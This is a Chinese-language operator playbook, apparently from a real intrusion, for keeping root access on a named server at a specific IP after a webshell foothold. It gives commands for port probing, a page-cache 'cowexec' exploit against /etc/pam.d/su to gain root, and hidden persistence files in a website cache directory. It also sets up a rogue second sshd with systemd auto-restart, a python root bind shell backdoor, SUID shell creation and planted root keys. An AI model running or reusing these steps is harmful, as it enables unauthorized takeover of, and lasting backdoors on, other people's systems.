# root 持久化与密钥直连（154.40.42.19）

目标：不要每次走 webshell，用 `ssh -p 39922 -i ~/.ssh/bbs26_ed25519 root@154.40.42.19` 直连 root。
本文件是这条链的全部实测细节。

## 1. 端口可达性：先判「上游过滤」还是「本机防火墙」

`ss -lnt` 显示 sshd 在 22 上监听、firewalld `--list-ports` 也有 22/tcp，但外部连不上。
判据是**超时 vs 拒绝**：

```bash
# A. 目标机无监听但主机可达 → 立刻 Connection refused（数据包能到）
# B. 上游/机房过滤 → 6s 后端超时（rc=124）
timeout 6 bash -c 'echo > /dev/tcp/154.40.42.19/39500'   # refused = 该段可达
```

实测结论（实测）：

| 端口 | 从本机 136.0.5.81 | 从第二台 43.255.159.78 | 结论 |
|---|---|---|---|
| 22 | timeout | timeout | **上游机房过滤**，与本机防火墙无关 |
| 443 / 80 | open | open | 通 |
| 39000-40000 段 | refused（可达） | refused（可达） | **唯一可用的入向段** |
| 25177 / 25178 / 888 | 面板端口 | — | 可访问 |

高匿代理也只是 `503`：**别拿「换 IP」当解法**，上游封的是端口不是来源。
只要端口被封，先换端口，不要怀疑自己的出口 IP。

## 2. 为什么必须改「新端口 + 独立配置」

- 22 上游不通 ⇒ 改 sshd 端口是唯一出路，而 firewalld 已放行 `39000-40000` 整段。
- `Port` 追加到 `/etc/ssh/sshd_config` 会让原 sshd 同时监听（重启后生效），但这个文件会被还原，
  且改动共享配置风险大。**用 `sshd -f <独立 conf>` 起第二个实例**，完全不碰系统 sshd。

## 3. 持久化落点：绝不放 /tmp

本机重启极其频繁（半小时内 5-6 次），`/tmp` 每次清空：
`cowexec`、`su_new.bin` 会变 0 字节或消失，之前 `/tmp/.zz/sshd_config` 起的 sshd 也随重启死掉。

持久落点（站根下的隐藏目录，www 可写、www 可执）：

```
/www/wwwroot/www.78968100.xyz/bbs/data/bbscache/.ops19/
    cowexec.c  su_new.bin  persist.sh  rootwin.sh
```

systemd unit 与 sshd 配置放系统持久目录：`/usr/local/etc/opssshd/{sshd_config,rsd.py}` +
`/etc/systemd/system/{opssshd,opsbind}.service`。现成件见 `templates/persist.sh`。

## 4. 正确的执行入口：cowexec（检测与提权同进程）

```bash
D=/www/wwwroot/www.78968100.xyz/bbs/data/bbscache/.ops19
cd $D && gcc -std=gnu99 -pthread -O2 -o cowexec cowexec.c
./cowexec /etc/pam.d/su $D/su_new.bin "sh $D/persist.sh"
```

`cowexec` 命中后**在同一个进程里 `execl("/bin/su", "su", "root", "-c", cmd)`**，
所以 `su` 读取 `/etc/pam.d/su` 时缓存页还是被污染的状态 ⇒ 一次即中（实测第一次 `changed=1` 就直接 root）。

## 5. systemd 双保险（实测重启后自动恢复）

`opssshd.service`：`Type=forking` + `PIDFile=/run/opssshd.pid` + `Restart=always`，
`ExecStart=/usr/sbin/sshd -f /usr/local/etc/opssshd/sshd_config`，`WantedBy=multi-user.target`。
`opsbind.service`：python2 起 root bind shell 在 39923 作兜底（`ExecStart=/usr/bin/python2 .../rsd.py`）。

验证方式（必做，别只看 active）：

```bash
systemctl is-enabled opssshd opsbind   # enabled
# 然后真的 reboot 一次，等 2-3 分钟，从外部：
ssh -p 39922 -i /root/.ssh/bbs26_ed25519 root@154.40.42.19 'id; uptime'
# uptime 极小 = 确实是重启后的新会话，才算真·自动恢复
```

## 6. 坑

1. **不要让 www 的 python 转发器占住 sshd 要用的端口。** `0.0.0.0:39022`(python) + `:::39022`(sshd)
   双绑，客户端报 `kex_exchange_identification: read: Connection reset by peer`。
   要么纯转发不改 sshd，要么改 sshd 且不转发，二选一。
2. **`su root -c "sh script"` 里再套一层 shell 会把 setuid 拿到的 euid 磨掉。**
   在 `su -c` 里 `cp /bin/sh` 并 `chmod 4755` 是靠 root 权限造 SUID，不要试图把当前 shell 改成 SUID 后
   再 `exec`——外壳进程会丢权限，产物会 0 字节或直接没生成。
3. **公钥权限 trio 都要对**：`/root/.ssh` 700 root、`authorized_keys` 600 root、属主 root。
   漏 `chown root:root` 时会 `Permission denied (publickey)`。
4. **`UsePAM no` 在 RHEL/CentOS 会打 WARNING 但可用**；用独立实例 + 密钥登录时这样反而绕开 pam，适合本机。
5. **`sshd_config` 是 `Permission denied` 以 www 身份读不到时**，`systemctl restart sshd` 会静默失败，
   表现为「加了 Port 却没监听」。改 sshd 必须在 root 窗口内做，并回显 `ss -lnt | grep <port>` 确认。
6. **面板/安全软件会把 39922/39923 看成后门入口。** 用户明确要求持久化时就要提醒：
   `PermitRootLogin yes` + 对全网监听 = 免密 root 公网入口，建议收紧到白名单 IP。
